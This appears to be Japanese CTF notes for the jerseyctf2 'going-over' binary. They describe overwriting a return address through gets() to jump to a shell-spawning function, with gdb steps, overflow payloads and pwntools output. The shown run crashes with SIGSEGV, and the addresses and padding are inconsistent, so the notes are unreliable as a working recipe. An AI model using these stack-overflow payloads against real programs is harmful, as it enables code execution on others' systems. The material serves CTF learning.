

# リターンアドレスの書き換え
gets()を介して、リターンアドレスを書き換える問題。
シェルを呼び出す関数が定義されているので、リターンアドレスをその関数にしたい。

gdbでgets()を呼び出すところで一旦ブレイクさせるため、
main+167にブレイクポイントを設定する。

```
(gdb) b *main+167
```

```abcdefghijklmnopqrstuvwxyz0123456789```を標準入力して、何バイトからリターンアドレスを書けばよいか見つける。


grab_ledge()の先頭アドレスは0x00000000004011b6

run <<< $(echo -ne "abcdefghijkl\xb7\x11\x40\x00\x00\x00\x00\x00")

$( python -c "print 'A'*24 + '\x67\x07\x40\x00\x00\x00\x00\x00'")
AAAAAAAAAAAAAAAAAAAAAAAA\x90\xc1\xd0\xb7*\x7f\x00\x00P\xa8\xfa\x96\xfe\x7f\x00\x00\xb7\x11@\x00\x00\x00\x00\x00

```
└─$ python3 exploit.py 
[+] Starting local process './going-over': pid 4130
[*] '/home/kali/share/ctf/jerseyctf2/bin/going-over/going-over'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[*] flag symbols: 0x4011b7
[*] payload: b'AAAAAAAAAAAAAAAAAAAAAAAA\x90\xc1\xd0\xb7*\x7f\x00\x00P\xa8\xfa\x96\xfe\x7f\x00\x00\xb7\x11@\x00\x00\x00\x00\x00'
/usr/local/lib/python3.9/dist-packages/pwnlib/tubes/tube.py:822: BytesWarning: Text is not bytes; assuming ASCII, no guarantees. See https://docs.pwntools.com/#bytes
  res = self.recvuntil(delim, timeout=timeout)
[*] Switching to interactive mode

[*] Process './going-over' stopped with exit code -11 (SIGSEGV) (pid 4130)
Let's try this AAAAAAAAAAAAAAAAAAAAAAAA\x90\xc1\xd0\xb7*\x7f and hope it works D:
[*] Got EOF while reading in interactive
$ 
[*] Interrupted

```